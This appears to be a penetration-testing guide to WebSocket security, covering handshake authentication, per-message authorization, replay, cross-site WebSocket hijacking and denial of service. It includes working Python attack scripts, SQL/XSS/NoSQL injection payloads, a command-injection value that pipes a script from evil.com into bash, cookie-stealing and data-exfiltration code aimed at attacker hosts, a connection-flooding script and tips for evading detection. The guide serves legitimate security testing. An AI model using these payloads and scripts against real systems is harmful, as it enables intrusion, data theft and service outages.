# WebSocket Security Testing

> **OWASP Mapping:** WSTG-CLNT-10 — Testing WebSockets
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-346
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

WebSockets provide full-duplex, persistent communication channels between clients and servers, enabling real-time features such as chat, live notifications, collaborative editing, and streaming data. Unlike HTTP request-response cycles, WebSocket connections remain open, and both sides can send messages at any time. This fundamentally different communication model introduces security challenges that traditional HTTP security controls do not address.

WebSocket security is frequently overlooked in penetration tests because many testers focus exclusively on HTTP traffic. WebSocket connections bypass standard HTTP security headers, are not covered by most WAF rules, and often implement authentication only during the initial handshake. Once the connection is established, individual messages may lack authorization checks, making them a high-value target for privilege escalation and data exfiltration.

## Technical Deep-Dive

### WebSocket Protocol Fundamentals

**The handshake (HTTP Upgrade):**
```http
GET /ws/chat HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://target.com
Cookie: session=abc123
```

**Server response:**
```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

After the handshake, communication switches from HTTP to the WebSocket protocol over the same TCP connection.

**Frame types (opcodes):**
- `0x1` — Text frame (UTF-8)
- `0x2` — Binary frame
- `0x8` — Connection close
- `0x9` — Ping
- `0xA` — Pong

### Authentication Testing

WebSocket authentication is handled in three common patterns, each with different vulnerabilities.

**Pattern 1: Cookie-based (during handshake)**
```http
GET /ws/chat HTTP/1.1
Cookie: session=abc123def456
Upgrade: websocket
```

Vulnerabilities:
- Cookie is sent automatically — vulnerable to CSWSH (see below)
- No re-authentication after initial handshake
- Session expiration may not close the WebSocket connection

**Pattern 2: Token in URL parameter**
```
wss://target.com/ws/chat?token=eyJhbGciOi...
```

Vulnerabilities:
- Token exposed in server logs, Referer headers, and browser history
- Token may be visible in proxy logs
- No mechanism for token rotation during long-lived connections

**Pattern 3: Token in first message**
```json
// Client sends authentication as first message
{"type": "auth", "token": "eyJhbGciOi..."}

// Server responds
{"type": "auth_result", "status": "ok"}
```

Vulnerabilities:
- What happens if you skip the auth message and send data directly?
- Is the connection closed if auth fails, or does it remain open?
- Can you re-authenticate with a different token mid-connection?

**Testing authentication enforcement:**
```python
import websocket
import json

# Connect without any authentication
ws = websocket.create_connection("wss://target.com/ws/chat")

# Skip auth message, try sending data directly
ws.send(json.dumps({"type": "message", "channel": "admin", "text": "test"}))
result = ws.recv()
print(f"Response without auth: {result}")

# Connect and send invalid token
ws2 = websocket.create_connection("wss://target.com/ws/chat")
ws2.send(json.dumps({"type": "auth", "token": "invalid"}))
result = ws2.recv()
# If connection stays open, try sending data
ws2.send(json.dumps({"type": "get_users"}))
print(f"Response after bad auth: {ws2.recv()}")
```

### Authorization Testing Per Message Type

Once connected, each WebSocket message type should enforce authorization independently.

```python
import websocket
import json

ws = websocket.create_connection("wss://target.com/ws/app",
    cookie="session=regular_user_session")

# Test different message types with regular user credentials
test_messages = [
    # Normal user operations
    {"type": "get_profile", "user_id": "self"},

    # Access another user's data
    {"type": "get_profile", "user_id": "1002"},

    # Admin operations
    {"type": "admin_broadcast", "message": "test"},
    {"type": "delete_user", "user_id": "1002"},
    {"type": "get_all_users"},
    {"type": "update_role", "user_id": "self", "role": "admin"},

    # Internal operations
    {"type": "debug_info"},
    {"type": "get_config"},
    {"type": "execute_query", "sql": "SELECT 1"},
]

for msg in test_messages:
    ws.send(json.dumps(msg))
    response = ws.recv()
    print(f"Message type '{msg['type']}': {response[:200]}")
```

### Injection Attacks via WebSocket Messages

WebSocket messages are processed server-side and may interact with databases, file systems, or command execution — all injection vectors remain relevant.

**SQL Injection:**
```json
{"type": "search", "query": "test' OR '1'='1' --"}
{"type": "get_message", "id": "1 UNION SELECT username, password FROM users--"}
```

**XSS (stored via WebSocket, reflected to other users):**
```json
{"type": "chat_message", "text": "<img src=x onerror=alert(document.cookie)>"}
{"type": "update_name", "name": "<script>fetch('https://evil.com/'+document.cookie)</script>"}
```

**Command Injection:**
```json
{"type": "ping_host", "host": "127.0.0.1; cat /etc/passwd"}
{"type": "generate_report", "filename": "report.pdf; curl https://evil.com/shell.sh | bash"}
```

**NoSQL Injection:**
```json
{"type": "login", "username": {"$gt": ""}, "password": {"$gt": ""}}
```

### WebSocket Message Tampering and Replay

**Message tampering in Burp Suite:**
1. WebSocket messages appear in the "WebSockets history" tab
2. Right-click a message and "Send to Repeater" for modification
3. Use match/replace rules for automated WebSocket message modification
4. Intercept and modify messages in real-time via the Intercept tab

**Replay attacks:**
```python
import websocket
import json

# Capture a legitimate message (e.g., a funds transfer)
legitimate_message = {
    "type": "transfer",
    "from": "account_a",
    "to": "account_b",
    "amount": 100,
    "timestamp": "2026-01-15T10:30:00Z",
    "nonce": "abc123"
}

# Replay the exact same message
ws = websocket.create_connection("wss://target.com/ws/banking",
    cookie="session=valid_session")

# Send multiple times — does the server reject duplicates?
for i in range(5):
    ws.send(json.dumps(legitimate_message))
    print(f"Replay {i+1}: {ws.recv()}")
```

Test whether the server:
- Validates message timestamps
- Enforces nonce/idempotency
- Detects and blocks duplicate messages
- Rate-limits message frequency

### Cross-Site WebSocket Hijacking (CSWSH)

CSWSH occurs when a WebSocket endpoint relies on cookies for authentication but does not validate the Origin header, allowing a malicious website to establish a WebSocket connection using the victim's cookies.

**Testing for CSWSH:**
```html
<!-- Host this on attacker-controlled site -->
<script>
var ws = new WebSocket("wss://target.com/ws/app");

ws.onopen = function() {
    // Connection uses victim's cookies automatically
    ws.send(JSON.stringify({"type": "get_profile"}));
};

ws.onmessage = function(event) {
    // Exfiltrate data to attacker
    fetch("https://attacker.com/collect", {
        method: "POST",
        body: event.data
    });
};
</script>
```

**Verification steps:**
1. Log into the target application normally
2. Open a separate page (or use browser console on a different origin)
3. Attempt to create a WebSocket connection to the target
4. If the connection succeeds and provides authenticated responses, CSWSH is confirmed

**What makes CSWSH possible:**
- `Sec-WebSocket-Key` is NOT a CSRF token — it is a random nonce for protocol validation only
- Cookies are sent automatically during the WebSocket handshake
- The `Origin` header is present but the server may not validate it
- Standard CSRF tokens in HTTP headers do not apply to the WebSocket handshake

**CSWSH mitigation bypass testing:**
```javascript
// If Origin is checked, try:
// 1. Subdomain (if wildcard matching)
// target.com allows *.target.com
// Use attacker.target.com or target.com.attacker.com

// 2. Null origin (data: URIs, sandboxed iframes)
// <iframe sandbox="allow-scripts" src="data:text/html,<script>
// var ws = new WebSocket('wss://target.com/ws');
// </script>">

// 3. No Origin header (some browser/proxy configurations)
```

### Rate Limiting and DoS via WebSocket

WebSocket connections are persistent, making them susceptible to resource exhaustion.

```python
import websocket
import json
import threading

# Open many concurrent connections
connections = []
for i in range(1000):
    try:
        ws = websocket.create_connection("wss://target.com/ws/app")
        connections.append(ws)
        print(f"Connection {i+1} established")
    except Exception as e:
        print(f"Connection {i+1} failed: {e}")
        break

# Flood messages on a single connection
ws = websocket.create_connection("wss://target.com/ws/app")
for i in range(100000):
    ws.send("A" * 65536)  # Large messages

# Slowloris-style: open connections and send data very slowly
ws = websocket.create_connection("wss://target.com/ws/app")
import time
while True:
    ws.send("a")
    time.sleep(30)  # Keep connection alive with minimal data
```

### Insecure WebSocket (ws:// vs wss://)

```bash
# Check if the application uses unencrypted WebSockets
# Look for ws:// in JavaScript source code
# Monitor network traffic for WebSocket connections on port 80

# Test if wss:// endpoint also accepts ws:// connections
# Many implementations support both, with ws:// exposing all data in transit
```

If `ws://` is used, all WebSocket traffic including authentication tokens and message content is transmitted in plaintext and can be intercepted on the network.

### Burp Suite WebSocket Testing

**Setup:**
- WebSocket traffic is automatically captured when proxying through Burp
- View WebSocket messages in Proxy > WebSockets history
- Filter by direction (client-to-server vs server-to-client)

**Testing workflow:**
1. Use the application normally to generate WebSocket traffic
2. Review all message types in WebSockets history
3. Send messages to Repeater for modification and resending
4. Set up Intercept rules specifically for WebSocket messages
5. Use Extender > BApp Store for WebSocket-specific extensions
6. Match/Replace rules can automate message modification

## Detection & Mitigation Awareness

**What defenders monitor:**
- WebSocket connection volumes per client
- Message frequency and size anomalies
- Cross-origin WebSocket connections (CSWSH attempts)
- Injection patterns in WebSocket message content
- Unauthorized message types from non-privileged users
- Connections that persist beyond expected session duration

**Evasion considerations:**
- WebSocket traffic often bypasses traditional WAF rules
- Binary WebSocket frames are harder to inspect than text frames
- Long-lived connections may evade per-request logging
- Message-level attacks do not generate new HTTP requests in logs
- Fragmented WebSocket messages may bypass content inspection

**Common WebSocket security controls:**
- Origin header validation during handshake
- Per-message authentication tokens (not just handshake cookies)
- Message rate limiting
- Input validation on all message fields
- Message size limits
- Connection timeouts and heartbeat monitoring
- TLS enforcement (wss:// only)

## Cross-References

- [WebSocket Hijacking](../07-client-side-attacks/websocket-hijacking.md) — Client-side WebSocket attack techniques
- [REST API Testing](rest-api-testing.md) — Complementary API testing methodology
- [GraphQL Attacks](graphql-attacks.md) — GraphQL subscriptions use WebSockets

## References

- OWASP Testing Guide — WSTG-CLNT-10: Testing WebSockets
- RFC 6455 — The WebSocket Protocol
- PortSwigger Web Security Academy — WebSocket Vulnerabilities
- Burp Suite Documentation — WebSocket Testing
- "WebSocket Security" — OWASP Cheat Sheet Series
